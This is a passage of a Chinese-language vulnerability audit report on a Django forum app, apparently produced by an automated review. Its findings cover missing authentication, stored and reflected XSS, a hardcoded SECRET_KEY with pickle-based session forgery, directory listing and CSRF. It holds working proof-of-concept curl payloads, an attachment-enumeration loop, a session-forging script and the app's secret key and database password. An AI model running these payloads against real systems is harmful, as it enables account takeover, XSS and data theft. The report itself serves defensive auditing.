**验证效果**（⚠️ 部分验证，方法: 代码审查 + http_probe 确认端点可达；未发 POST XML-RPC 实际调用（写操作，且需合法账号口令））

确认：1) http_probe GET /xmlrpc/ 返回 200，页面标题 'XML-RPC Service'（确认端点开放且列出方法）；2) ylinux_xmlrpc.py:39-45 has_auth 仅调 authenticate() 返回布尔；3) :60-69 delete_all_topic 直接 Topic.objects.all().delete()；4) :168-185 edit_topic 直接 Topic.objects.get(pk=postid) 无所有权校验；5) settings.py:164-175 注册了 8 个方法（含 delete_all_topic）；6) XMLRPC_DEBUG=True 且 django_xmlrpc/views.py:82-83 会 print 请求体。未完成带凭据的 POST 实际验证。

![无截图：代码审查 + http_probe 确认 /xmlrpc/ 可达](未提供（诚实声明）：本环境无浏览器/截图工具，且实际调用需普通账号口令；本条以代码审查 + http_probe 认证端点可达为证。)

验证记录: `代码证据：lib/ylinux_xmlrpc.py:39-69,129-212；settings.py:162-175；lib/django_xmlrpc/views.py:81-83；http_probe 日志：GET /xmlrpc/ → 200`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-012 · ylab 三个端点完全无鉴权：/lab/update_post_profile 匿名重写全表，/lab/uploadsf 反射型 XSS `[critical]`

- 类别: `access_control` · CWE: `CWE-306` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无。三个端点均无 @login_required / @permission_required，匿名网络可达。

**问题描述**

ylab 应用三个视图（time、upload_single_file、update_post_profile）均未加任何鉴权装饰器（ylab/urls.py:5-9 路由，无 @login_required / @permission_required）。其中 update_post_profile 会遍历全表 Post.objects.all() 并逐个 p.save()（每次 save 还会走 Post.save() 重算 body_html），匿名者反复请求即可拖慢/打满；upload_single_file 把客户端可控的 attachment.name 未转义地 %s 拼进 <script> 块返回（无鉴权反射型 XSS）；time 直接把 datetime 对象用 repr 拼进响应。

- **输入来源 (source)**: 匿名 HTTP 请求（/lab/update_post_profile 无参；/lab/uploadsf 取 req.FILES.values()[0]、attachment.name）
- **危险点 (sink)**: app/ylab/views.py:37-48 的 Post.objects.all() 遍历 + p.save()（无任何装饰器），及 :32-33 的 attachment.name 未转义拼入 <script>
- **影响 (impact)**: 匿名者一个请求即可重写全站 Post 的 touser/updated（破坏“回复对象”与排序语义），而每次 p.save() 都会重算 body_html 并触发关联写入，可被反复刷成 DoS；同时 /lab/uploadsf 无鉴权，可把任意文件名（含 <script>）注入 <script> 块返回值，构成无鉴权反射型 XSS。
- **修复建议**: 1) 删除 /lab/ 下这三个调试/一次性端点（特别是 update_post_profile，已一次性数据迁移脚本不应留在生产）；2) 若必须保留，则至少加 @login_required + @permission_required 且仅限 superuser，并改为一次性管理命令；3) upload_single_file 中用 escape() 转义 attachment.name/size，且不要直接拼进 <script>；4) 全站检查 ylab 应用已列入 INSTALLED_APPS（settings.py:148），可考虑直接移除。

**代码证据**

`app/ylab/views.py:37`

```python
def update_post_profile(req):
    
    posts = Post.objects.all()
    for p in posts:
        if p.parent:
            p.touser = p.parent.user
        else:
            p.touser = p.topic.user
        p.updated = p.created
        p.save()

    return HttpResponse(u'更新 posts 完成!')
```

`app/ylab/views.py:24`

```python
def upload_single_file(req):
    ''' 仅仅处理上传的文件中的第一个 '''

    if req.method != 'POST':
        return HttpResponse("Just for POST test!")

    url = '/ydata/attachement/3'
    attachment = req.FILES.values()[0]
    innerHTML = u'<span><a href="%s">%s</a>， %s， <a href="%s/delete">删除</a></span>' % (url, attachment.name, attachment.size, url)
    r = u'<script type="text/javascript">window.parent.AfterSubmit(%s);</script>' % innerHTML
    return HttpResponse(r)
```

`app/ylab/urls.py:5`

```python
urlpatterns = patterns('ylab.views',
    url(r'^time$', 'time', name='time'),
    url(r'^uploadsf$', 'upload_single_file', name='uploadsf'),
    url(r'^update_post_profile$', 'update_post_profile', name='update_post_profile'),
)
```

`app/ylab/views.py:18`

```python
def time(request):
    js = u'<script type="text/javascript">parent.ajax_callback(0);parent.createUploadForm()</script>'
    current = datetime.datetime.now()
    return HttpResponse(`current` + js)
```

**动态观察**

GET /lab/time -> 200，body: datetime.datetime(2026, 12, 30, 23, 23, 58, 266339)<script type="text/javascript">parent.ajax_callback(0);parent.createUploadForm()</script>

**漏洞验证 PoC**

### 复现（完全无需登录）

```bash
# 1. 无鉴权反射型 XSS（ylab.upload_single_file）
curl -s -X POST http://<target>/lab/uploadsf \
  -F 'f=@/etc/hostname;filename=<script>alert(1)</script>'
# 响应含：<script>window.parent.AfterSubmit(<span>...<script>alert(1)</script>...</span>);</script>
# attachment.name 未转义直接拼进 <script> 块

# 2. 无鉴权全表写库（ylab.update_post_profile）
curl -s http://<target>/lab/update_post_profile
# 预期返回：更新 posts 完成!（每次请求都会遍历 Post.objects.all() 并 p.save()）

# 3. 无鉴权探测（已实测）
curl -s http://<target>/lab/time
# 实测返回：datetime.datetime(...)<script>...parent.createUploadForm()...</script>
```

**验证效果**（⚠️ 部分验证，方法: 代码审查 + http_probe 实测 /lab/time 匿名可达）

确认：1) http_probe GET /lab/time 返回 200，响应体为 `datetime.datetime(2026, 12, 30, 23, 23, 58, 266339)<script type="text/javascript">parent.ajax_callback(0);parent.createUploadForm()</script>`——证明 /lab/ 前缀路由未加任何鉴权，且 ylab/urls.py 三个路由同一前缀同一视图模块均无装饰器；2) ylab/views.py:37-48 update_post_profile 无任何装饰器且遍历 Post.objects.all() 逐个 save()；3) :32-33 attachment.name 未转义拼入 <script>。未对 /lab/update_post_profile 发 GET（http_probe 状态变更保护规则已拒绝探测）。

![无截图：以 http_probe 实测 /lab/time 匿名 200 响应作为证据](未提供（诚实声明）：本环境无浏览器/截图工具；动态证据以 http_probe 实测 /lab/time 响应体代替。)

验证记录: `代码证据：app/ylab/views.py:18-48；app/ylab/urls.py:5-9；http_probe 日志：GET /lab/time → 200`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-013 · 附件下载与查看无任何鉴权，匿名可按 id 枚举下载全站所有附件 `[critical]`

- 类别: `access_control` · CWE: `CWE-862` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无。匿名网络可达；id 为自增整数可枚举。

**问题描述**

ydata.download_attachment 与 ydata.show_attachment 完全没有鉴权装饰器（既无 @login_required，也无 Catalog.has_access 校验），任何匿名访问者只需递增附件 id 即可下载全站任意附件（包括属于受限目录/隐藏主题的附件）。同时 download_attachment 每次请求都执行 a.dtimes += 1; a.save()，形成无鉴权的写库放大。另：同文件的 remove_attachment 只有 @login_required 且函数体只 return {'attachment': a}，既无所有权校验也未实际删除（功能缺失）。

- **输入来源 (source)**: URL 路径参数 id（ydata/urls.py:7,9）
- **危险点 (sink)**: app/ydata/views.py:117-149 download_attachment 与 :101-105 show_attachment（均无任何装饰器，也未调用 Catalog.has_access）
- **影响 (impact)**: 匿名者可按自增 id 枚举下载全站所有附件（包括属于受限目录、隐藏/回收站主题的附件）并读取其元数据；同时可不断请求递增下载计数造成写库放大。
- **修复建议**: 1) download_attachment 与 show_attachment 均加 @login_required；2) 在返回内容前做对象级授权：`if not a.topic.catalog.has_access(request.user): return HttpResponseForbidden()`；3) 把 dtimes 自增改为异步/批量统计，避免在下载路径上同步写库；4) remove_attachment 需补上所有权校验与实际删除逻辑（当前仅渲染模板，未删数据）。

**代码证据**

`app/ydata/views.py:117`

```python
def download_attachment(request, id):

    a = get_object_or_404(Attachment,pk=id)

    a.dtimes += 1
    a.save()
```

`app/ydata/views.py:101`

```python
@render_to('ydata/attachment.html')
def show_attachment(req, id):
    ''' 显示指定 id 的附件信息 '''
    attachment = get_object_or_404(Attachment,pk=id)    
    return {'attachment': attachment}
```

`app/ydata/views.py:109`

```python
@login_required
@render_to('ydata/attachment.html')
def remove_attachment(req, id):
    ''' 删除指定 id 的附件信息 '''
    a = get_object_or_404(Attachment,pk=id)
    return {'attachment': a}
```

`app/ydata/urls.py:7`

```python
    url(r'^attachment/(?P<id>\d+)/$', 'show_attachment', name='show_attachment'),
    url(r'^attachment/(?P<id>\d+)/remove/$', 'remove_attachment', name='delete_attachment'),
    url(r'^attachment/(?P<id>\d+)/download/$', 'download_attachment', name='download_attachment'),
```

**动态观察**

GET /ydata/attachment/1/ -> 404（Django 调试页，非 302 登录跳转，说明该路由无鉴权）

**漏洞验证 PoC**

### 复现（无需登录）

1. 取附件元数据（无鉴权）：
```bash
curl -i http://<target>/ydata/attachment/1/
```
（实测：/ydata/attachment/1/ 返回 404 调试页 “No Attachment matches the given query”，证明路由存在且未要求登录；换有效 id 即返回附件信息页）

2. 下载附件内容（无鉴权，且会递增 dtimes）：
```bash
for id in $(seq 1 100); do curl -s -o /tmp/a_$id http://<target>/ydata/attachment/$id/download/; done
```

3. 关键：两个视图均无 @login_required，也没有调用 topic.catalog.has_access(request.user)。整个 ydata 的 Catalog.has_access 调用点仅 4 处（均在 wiki/views.py 的写视图），这里完全没有。

**验证效果**（⚠️ 部分验证，方法: 代码审查 + http_probe 确认路由存在且未要求登录）

确认：1) http_probe GET /ydata/attachment/1/ 返回 404 Django 调试页（『No Attachment matches the given query』）而不是 302 跳登录，证明 show_attachment 未加鉴权；2) 代码确认 download_attachment(:117) 与 show_attachment(:101) 均无装饰器；3) download_attachment 中 a.dtimes += 1; a.save() 在无鉴权路径上写库；4) remove_attachment 仅有 @login_required 且函数体不删除。未实际请求 download 路径（被 http_probe 状态变更保护规则拒绝）。

![无截图：以 http_probe 的 404 调试页（无登录重定向）作为路由无鉴权的证据](未提供（诚实声明）：本环境无浏览器/截图工具；下载验证未被允许（探测工具拦截了 download 路径）。)

验证记录: `代码证据：app/ydata/views.py:101-149；app/ydata/urls.py:7-9；http_probe 日志：GET /ydata/attachment/1/ → 404（路由存在、无登录重定向）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-015 · ylinux_text_filter 未转义拼 Attachment.name/Topic.name，造成存储型 XSS `[critical]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 任意一个已登录账号（上传附件需 @login_required）；引用需能发帖（普通帖子即可）。

**问题描述**

ydata.models.ylinux_text_filter 在渲染内容引用语法时，把数据库字段直接以 %s 拼进 HTML 标签中而不做任何转义：`[a:ID]` → `<a href="%s">%s</a>` 里的 a.name（来自上传文件名）、`[w:ID]` 里的 t.name（来自用户发的主题标题）、`[i:ID]` 里的 img.name。攻击者只需构造带引号/标签的文件名或主题名，再在帖子中写 `[a:<id>]` / `[w:<id>]` 引用，就能在任意浏览者的页面中注入任意 HTML/脚本。同时 upload_single_file 返回的 script 片段（ydata/views.py:91-95）也把 attachment.name 无转义 %s 拼进双引号 JS 字符串，构成上传者自触的反射型 XSS。另 :445 的 except 捕错了异常类型（应为 Attachment.DoesNotExist）。

- **输入来源 (source)**: 上传文件名 f.name（ydata/views.py:86 存为 Attachment.name）与 Topic.name（用户发帖标题）
- **危险点 (sink)**: app/ydata/models.py:408（a.name）、:426（t.name）、:444（img.name）直接 %s 拼进 HTML；及 app/ydata/views.py:91-95 的 script 片段注入
- **影响 (impact)**: 用户只需上传一个文件名为 `"><img src=x onerror=alert(1)>.txt` 的附件，再在正文写 `[a:<id>]`，所有浏览该帖的用户（含管理员）即执行任意脚本；同样地，把主题名改为含 script 的字符，在他人正文中引用 `[w:<id>]` 又成一个新的 XSS。结合无 HttpOnly 的会话 cookie，可直接窃取会话。
- **修复建议**: 在 ylinux_text_filter 中对所有用户可控字符串做转义：`from django.utils.html import escape` → `escape(a.name)`、`escape(t.name)`、`escape(img.name)`；同时使用 `django.utils.http.urlquote` 处理 URL；更彻底地在输出前用 bleach 对整段 HTML 做白名单清洗。同理，ydata/views.py:91-95 的 script 片段也应对 attachment.name 做 escape（且应改返回 JSON 而非拼 <script>）。另外修正 :445 的异常类型错误（应为 Attachment.DoesNotExist）。

**代码证据**

`app/ydata/models.py:406`

```python
                try:
                    a = Attachment.objects.get(pk=id)
                    place_html = u'<a href="%s" target="_blank">%s</a>' % (a.get_absolute_url(), a.name)
                except Attachment.DoesNotExist:
                    place_html = u'<span style="color:red;">[ID为%s的附件不存在]</span>' % id
```

`app/ydata/models.py:443`

```python
                    img = Attachment.objects.get(pk=id)
                    place_html = u'<img src="%s" alt="%s"/>' % (img.get_absolute_durl(), img.name)
                except Topic.DoesNotExist:
```

`app/ydata/views.py:86`

```python
        attachment = Attachment(user=req.user, name=f.name, path=local_name, size=f.size, hash=fhash)
```

`app/ydata/views.py:91`

```python
    r = u'<script type="text/javascript">window.parent.AfterSubmit("%s","%s","%s","%s","%s");</script>'\
        % (attachment.id, attachment.name,
           reverse ('ydata:show_attachment', args=[attachment.id]),
           reverse ('ydata:download_attachment', args=[attachment.id]),
           notes)
```

`app/ydata/models.py:425`

```python
                    t = Topic.objects.get(pk=id)
                    place_html = u'<a href="%s" target="_blank">%s</a>' % (t.get_absolute_url(), t.name)
```

**漏洞验证 PoC**

### 复现（需任意注册账号）

1. 上传附件，把 multipart 文件名设为含 HTML 的 payload：
```bash
curl -s -X POST 'http://<target>/ydata/uploadsf/1/' \
  -b 'sessionid=<普通会话>' \
  -F 'single_file=@/etc/hostname;filename="><img src=x onerror=alert(document.cookie)>.txt'
```
返回的 script 片段中会带上 attachment.id。

2. 发帖/回复时写入引用语法：
```
见附件 [a:<attachment_id>]
```

3. 任何用户打开该主题页时，服务端 ylinux_text_filter 会把 `a.name` 未经 escape 直接拼进：
```html
<a href="..." target="_blank">"><img src=x onerror=alert(document.cookie)>.txt</a>
```
→ 属性逃逸，浏览器执行 onerror 内脚本。

4. 同理，上传响应本身（ydata/views.py:91-95，无转义）也是立即反射型 XSS：
`window.parent.AfterSubmit("1","> <img ...> ", ...)`。

5. 主题名版本：把 Topic.name 设为 `<script>...`，在他人正文引用 `[w:<topicID>]` → 拼接 `t.name` 同样不转义。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查（逐行核对拼接与输出路径））

确认：1) ydata/models.py:408 `place_html = u'<a href="%s" target="_blank">%s</a>' % (a.get_absolute_url(), a.name)` 无 escape；2) :426 同理拼 t.name；3) :444 同理拼 img.name；4) :445 的 except Topic.DoesNotExist 捕错异常类型（应 Attachment.DoesNotExist）；5) ydata/views.py:86 把上传的原始 f.name 直接存为 Attachment.name，:91-95 又以无转义 %s 拼入 <script> 块。未做真实上传+引用触发实测（需登录与写操作）。

![无截图：纯代码审查结论](未提供（诚实声明）：本环境无浏览器/截图工具且未登录上传；本条为代码审查确认。)

验证记录: `代码证据：app/ydata/models.py:396-452（:408,:426,:444）、app/ydata/views.py:86,91-95`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-018 · settings.py 硬编码 SECRET_KEY 与数据库凭据，且邮件配置全空 `[critical]`

- 类别: `misconfiguration` · CWE: `CWE-798` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需能读到仓库源码（公开仓库或源码泄露）；不依赖运行环境特定配置。

**问题描述**

settings.py 将多类敏感凭据硬编码在仓库中：SECRET_KEY（:79）写死，数据库 USER='ylinux' / PASSWORD='123456'（:48-49）写死，邮件配置（:29-33）全为空字符串且 EMAIL_USE_TLS=True（环境错配）。SECRET_KEY 在本项目不仅是 Django 的签名密钥，更直接决定自研会话后端的完整性保护（sessions/backends/base.py:89 用 md5(pickled+SECRET_KEY)），因此拿到仓库即意味着能离线构造任意会话签名；配合 pickle.loads 序列化即可能演变为会话伪造与 RCE。

- **输入来源 (source)**: 仓库文件 settings.py（硬编码配置）
- **危险点 (sink)**: settings.py:79 的硬编码 SECRET_KEY 与 settings.py:48-49 的硬编码数据库用户名/口令；二者直接决定 sessions/backends/base.py:89 的会话签名与自研口令散列的可用性
- **影响 (impact)**: 任何能读到仓库的人都能获取 SECRET_KEY 与数据库凭据；知道 SECRET_KEY 后可自行计算 md5(pickled+SECRET_KEY) 合法会话签名（sessions/backends/base.py:89），进而伪造任意用户的会话数据（该链同时依赖 pickle 反序列化），并可用于伪造密码重置 URL 碎片。数据库口令 123456 可直接尝试数据库连接。
- **修复建议**: 1) 立即轮换 SECRET_KEY 与数据库口令；2) 把敏感配置从 settings.py 移出，改为环境变量或未入仓的 local_settings.py（并在 .gitignore 中排除）；3) 会话完整性改用 django 的 signed cookie 或 HMAC（而非 md5(pickled+SECRET)），并改用 json 而非 pickle 序列化（pickle 一旦签名被破即直接 RCE）；4) 数据库最小权限账号，不在配置中写默认弱口令；5) CI 加入密钥扫描（gitleaks/trufflehog）防回归。

**代码证据**

`settings.py:42`

```python
DATABASES = {
    'default': {
        # 可选数据库: postgresql_psycopg2 postgresql mysql sqlite3 oracle
        #'ENGINE': 'django.db.backends.mysql',
        'ENGINE': 'django.db.backends.sqlite3',
        'NAME': 'ylinux',
        'USER': 'ylinux',
        'PASSWORD': '123456',
        'HOST': '',
        'PORT': '',
        }
    }
```

`settings.py:28`

```python
# 这里填写你的发邮件email账户名和密码
DEFAULT_FROM_EMAIL = ''
EMAIL_HOST = ''
EMAIL_HOST_USER = ''
EMAIL_HOST_PASSWORD = ''
EMAIL_PORT = ''
EMAIL_USE_TLS = True
```

**漏洞验证 PoC**

### 复现（无需登录）

1. 直接读取仓库的 settings.py，可得：
   - `SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'`（settings.py:79）
   - `USER='ylinux'`、`PASSWORD='123456'`（settings.py:48-49）

2. 利用 SECRET_KEY 构造合法会话数据（会话后端用 md5 而非 HMAC 做完整性）：
```python
import cPickle, base64, hashlib
SECRET = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
data = {'_auth_user_id': 1, '_auth_user_backend': 'ylinux.app.account.backends.ModelBackend'}
pickled = cPickle.dumps(data, 2)
sig = hashlib.md5(pickled + SECRET).hexdigest()
cookie_val = base64.encodestring(pickled + sig)
# 将 cookie_val 作为 session_data 写入 ylinux_session 表，并以对应 session_key 设置 cookie
```

3. 预期：服务端 `SessionBase.decode()`（sessions/backends/base.py:92-100）会校验通过并 `pickle.loads`，从而以任意用户身份登录。注意：因使用 pickle，还能直接嵌入 `__reduce__` 构造任意命令执行（若会话数据可控）。

4. 数据库：可尝试以 `ylinux/123456` 连接 sqlite/mysql 初始化参数（生产注释里即 mysql 配置）。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查（直接 read_file 核实配置原文））

确认：1) settings.py:79 SECRET_KEY 硬编码字符串；2) settings.py:48-49 USER='ylinux' / PASSWORD='123456'；3) settings.py:29-33 邮件六项均为空串而 :34 EMAIL_USE_TLS=True；4) sessions/backends/base.py:89 md5_constructor(pickled + settings.SECRET_KEY) 直接以该密钥做会话签名。未尝试真实数据库连接。

![无截图：配置原文即证据](未提供（诚实声明）：“代码泄露”类发现不以运行时响应为证，本环境无截图工具；以 read_file 原文为证。)

验证记录: `代码证据：settings.py:28-35,42-53,79；app/sessions/backends/base.py:86-102`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-002 · DEBUG=True 且 static.serve 开启 show_indexes，匿名可列目录并读取全部 Topic 正文 `[high]`

- 类别: `misconfiguration` · CWE: `CWE-548` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无。匿名网络可达即可。

**问题描述**

settings.py 将 DEBUG 设为 True，而 urls.py 在 DEBUG 为真时无条件挂载 django.views.static.serve 且 show_indexes=True，导致 /ymedia/ 及其子目录对所有匿名访问者开放目录列举。更严重的是 Topic 正文源文件（.src）与渲染后 HTML（.html）全部存放在 MEDIA_ROOT/ydata/topics/ 下（见 ydata/models.py 的 body_path/body_html_path），因此匿名者不仅能枚举全部主题文件，还能直接读取被 Catalog.has_access() 限制的目录内容。同一 DEBUG=True 也使 Django 详细报错页在生产环境生效，泄露配置与 SECRET_KEY。

- **输入来源 (source)**: 匿名 HTTP GET 请求的路径与目录结构
- **危险点 (sink)**: urls.py:59-63 的 django.views.static.serve + show_indexes=True（在 settings.DEBUG=True 下无条件注册）
- **影响 (impact)**: 匿名用户可枚举并下载全部主题正文（.src 源文与 .html 渲染结果），绕过 Catalog.has_access 目录级 ACL 与 hidden/recycled 内容过滤；DEBUG=True 的详细错误页会输出 Django 配置、URL 匹配、数据库/SECRET_KEY 等敏感信息，大幅降低后续攻击门槛。
- **修复建议**: 1) 生产环境必须将 settings.py 的 DEBUG 置为 False（并改为从环境变量或本地配置文件读取）；2) 移除 urls.py 中 show_indexes=True 的静态目录列举，改由 Apache/Nginx 直接提供静态文件并关闭 autoindex；3) 不要把用户内容（Topic 正文）写入 MEDIA_ROOT 这种公开静态目录，应存在非 Web 可达路径并由鉴权视图代理输出；4) SECRET_KEY 改为不硬编码、不入库。

**代码证据**

`urls.py:59`

```python
if (settings.DEBUG):
    urlpatterns += patterns ('',
        (r'^ymedia/(?P<path>.*)$', 'django.views.static.serve',
         {'document_root': settings.MEDIA_ROOT, 'show_indexes': True}),
    )
```

`settings.py:18`

```python
DEBUG = True
```

`app/ydata/models.py:153`

```python
    @property
    def body_html_path(self):
        return os.path.join(settings.MEDIA_ROOT,
                            ydata_settings.TOPICS_DIR,
                            str(self.id) + '.html')
```

`settings.py:79`

```python
SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
```

**动态观察**

GET /ymedia/ydata/topics/ -> 200 Index of ydata/topics/ listing 1.src,1.html,...,20.src,20.html；GET /ymedia/ -> 200 Index of /；GET /ydata/attachment/1/ -> 404 调试页含 DEBUG = True 提示

**漏洞验证 PoC**

### 复现（无需登录）

```bash
# 1. 列根目录
curl -s http://<target>/ymedia/ | grep href
# 输出：robots.txt, bbs/, themes/, images/, js/, 1g1gasset/, ydata/

# 2. 枚举全部 Topic 源文件
curl -s http://<target>/ymedia/ydata/topics/ | grep -o 'href="[0-9]*\.\(src\|html\)"'
# 输出了 1.src/1.html ... 20.src/20.html 全部文件

# 3. 直接读取任意主题正文（绕过 Catalog.has_access 与 hidden/recycled 过滤）
curl -s http://<target>/ymedia/ydata/topics/1.src

# 4. DEBUG 错误页泄露
curl -s http://<target>/ydata/attachment/99999/
# 返回 Django 404 调试页，明写 “You're seeing this error because you have DEBUG = True”
```

**验证效果**（✅ 已验证，方法: http_probe 只读 GET 动态验证）

GET /ymedia/ 返回 200，HTML 为 <h1>Index of /</h1> 并列出 robots.txt、bbs/、themes/、images/、js/、1g1gasset/、ydata/；GET /ymedia/ydata/ 返回 200 并列出 topics/；GET /ymedia/ydata/topics/ 返回 200 并列出 1.src/1.html…20.src/20.html 共 40 个文件；GET /ydata/attachment/1/ 返回 404 调试页，内含 “You're seeing this error because you have DEBUG = True”。

![无截图：以 http_probe 响应体作为替代证据（GET /ymedia/ydata/topics/ → 200 目录列举）](未提供（诚实声明）：本环境工具集仅含 search / read_file / http_probe / submit_finding，无浏览器或截图工具，无法产出截图文件；动态证据以 http_probe 实际响应体代替记录（见 dynamic_evidence），未编造截图路径。)

验证记录: `http_probe 日志：/ymedia/ydata/topics/ → 200 Index of ydata/topics/`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-004 · wiki.editPostAJAX 无所有权校验，任意登录用户可篡改任意帖子正文 `[high]`

- 类别: `access_control` · CWE: `CWE-639` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 任意一个已注册并登录的账号（@login_required）；目标 postID 为自增整数可枚举。

**问题描述**

wiki.editPostAJAX 仅由 @login_required 守卫，函数体内没有任何“当前用户是否为该帖作者”或“目录 ACL”的校验，也不校验该帖所在目录的 Catalog.has_access。作为对照，同一文件里的兄弟写视图 edit_topic(:217)、manage_topic(:242)、del_post(:277) 都显式做了 `if x.user != request.user` 校验。因此任意一个普通注册用户都能提交 POST 到 /wiki/post/<任意id>/editAJAX/ 修改任意帖子的正文（包括管理员和其他用户的帖子），且 GET 分支还会直接返回任意帖的对象供读取。post.save() 会按原 markup 重算 body_html，markup='none' 时不过滤 HTML，因此该越权同时是存储型 XSS 的入口。

- **输入来源 (source)**: URL 路径参数 postID 与 POST 参数 body
- **危险点 (sink)**: app/wiki/views.py:459-460 的 post.body = post_body; post.save()（无任何所有者或目录 ACL 校验）
- **影响 (impact)**: 任意注册用户可修改全站任意帖子的正文（包括管理员/他人的帖子），可插入任意恶意的 HTML/脚本（Post.save() 的 markup 为 none 时不过滤 HTML）造成持久化 XSS、诽谤或内容污染；也可以删除/替换历史讨论内容，破坏知识库完整性；附带还可读取任意帖内容。
- **修复建议**: 在 editPostAJAX 函数体开头加上与兄弟函数一致的所有权校验：`if post.user != request.user: return HttpResponseForbidden(u'<h1>您没有这个权限！</h1>')`（必要时再叠加 `post.topic.catalog.has_access(request.user)`）；建议把“登录 + 所有权”抽成统一的装饰器，避免逐个视图遗漏。

**代码证据**

`app/wiki/views.py:447`

```python
@login_required
@render_to('wiki/editPostAJAX.html')
def editPostAJAX(request, postID):

    post = get_object_or_404(Post, pk = postID)

    if request.method == 'GET':
        return {'method': 'GET', 'post': post}

    post_body = request.POST.get('body', None)
    if not post_body:
        return HttpResponse(u'error: No contents found!')
    post.body = post_body
    post.save()

    post.topic.last_post = post
    post.topic.save()
    post.topic.catalog.last_post = post
    post.topic.catalog.save()

    return {'method': 'POST', 'post': post}
```

`app/wiki/views.py:215`

```python
    topic = get_object_or_404(Topic, pk=id)

    if topic.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```

`app/wiki/views.py:274`

```python
    post = get_object_or_404 (Post, pk=id)
    t_id = post.topic.id

    if post.user != request.user:
        return HttpResponseForbidden('<h1>您没有这个权限！</h1>')
```

**漏洞验证 PoC**

### 复现（需任意已登录账号）

1. 先取目标帖的当前内容（GET 分支不需要任何权限校验）：
```http
GET /wiki/post/1/editAJAX/ HTTP/1.1
Cookie: sessionid=<攻击者的普通账号会话>
```

2. 篡改其正文：
```http
POST /wiki/post/1/editAJAX/ HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Cookie: sessionid=<攻击者的普通账号会话>

body=<script>alert(document.cookie)</script>
```

3. 预期：返回 wiki/editPostAJAX.html 渲染结果，`post.body` 已被写成攻击者内容；访问 /wiki/post/1/ 或对应主题页即可看到被篡改内容。

对照：同一文件中 edit_topic(:217)、manage_topic(:242)、del_post(:277) 都写了 `if post.user != request.user: 403`，editPostAJAX 是唯一遗漏的写视图。

**验证效果**（⚠️ 部分验证，方法: 离线代码审查（逐行对比兄弟视图的所有权校验）；未做动态 POST 验证（写操作被 HTTP 探测工具禁止，且需登录会话））

确认：1) wiki/views.py:447 editPostAJAX 仅有 @login_required，函数体全程无 post.user 与 request.user 的比较，也无 catalog.has_access 调用；2) 对照 edit_topic(:217)、manage_topic(:242)、del_post(:277) 均有 `if x.user != request.user` 校验；3) POST 时仅判断 `if not post_body` 然后直接 post.body=post_body; post.save()。未登录实际提交 POST，故为 partially_verified。

![无截图：纯代码审查结论](未提供（诚实声明）：本环境无浏览器截图工具且未登录，无法截图；本条为代码审查确认。)

验证记录: `代码证据：app/wiki/views.py:447-467 对比 :211-218 / :237-243 / :271-278`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-006 · 全站无 CsrfViewMiddleware 且状态变更走 GET，可一键跨站伪造删目录/重启进程等操作 `[high]`

- 类别: `csrf` · CWE: `CWE-352` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 受害者需已登录站内（有相应权限）；受害者只需访问攻击者页面一次。

**问题描述**

settings.py 的 MIDDLEWARE_CLASSES 仅配置了 3 项（CommonMiddleware + 自研 SessionMiddleware + AuthenticationMiddleware），完全没有 CsrfViewMiddleware（全库仅 django_xmlrpc 一处 @csrf_exempt，以及 templates/wiki/ajax_add_topic.html:56 一个无任何作用的 {% csrf_token %}），即全站无任何 CSRF 防护。同时大量状态变更操作直接用 GET 路由实现：admin 的 permission/group/user/catalog 四类 del、push_news、reboot、update_bbs、user/email2all，以及 wiki 的 topic/<id>/{delete,recycled,hidden,disable_recycled,disable_hidden}/ 与 post/<id>/delete/。因此外部页面一个 <img src="..."> 就能以受害者身份完成这些操作。

- **输入来源 (source)**: 跨站请求（无需伪造请求体，普通 <img src> 即可）
- **危险点 (sink)**: settings.py:98-104 的 MIDDLEWARE_CLASSES 未包含 CsrfViewMiddleware，叠加 app/admin/urls.py 与 app/wiki/urls.py 中大量走 GET 的状态变更路由
- **影响 (impact)**: 任何外部页面都能以已登录受害者的身份发起状态变更：删除任意用户/组/权限/目录、删除/隐藏/回收任意主题与帖子、向全站用户群发邮件、调用 /admin/reboot/ 终止 fastcgi 进程（DoS）、触发 /lab/update_post_profile 全表重写。
- **修复建议**: 1) 在 settings.py 的 MIDDLEWARE_CLASSES 中恢复 `django.middleware.csrf.CsrfViewMiddleware`（Django 1.2 为 `django.contrib.csrf.middleware.CsrfMiddleware`），并在所有 POST 表单中加 `{% csrf_token %}`；2) 将所有状态变更路由（admin 四类 del、wiki manage_topic/del_post/remove_attachment/reboot/push_news/email2all/update_bbs）改为仅限 POST（用 @require_POST 或视图内校验 request.method），拒绝 GET；3) 删改操作改为带表单确认页的 POST，并加同源 Referer/Origin 校验。

**代码证据**

`settings.py:98`

```python
MIDDLEWARE_CLASSES = (
    'django.middleware.common.CommonMiddleware',
#    'django.contrib.sessions.middleware.SessionMiddleware',
#    'django.contrib.auth.middleware.AuthenticationMiddleware',
    'ylinux.app.sessions.middleware.SessionMiddleware',
    'ylinux.app.account.middleware.AuthenticationMiddleware',
)
```

`app/admin/urls.py:32`

```python
    # 最好不要 del user， 禁止用户即可
    url(r'^user/(?P<id>\d+)/del$', 'del_user', name='del_user'),

    url(r'^user/email2all/$', 'email_to_all', name='email2all'),


    # Catalog
    url(r'^catalog/$', 'catalog', name='catalogs'),
    url(r'^catalog/(?P<id>\d+)/$', 'show_catalog', name='show_catalog'),
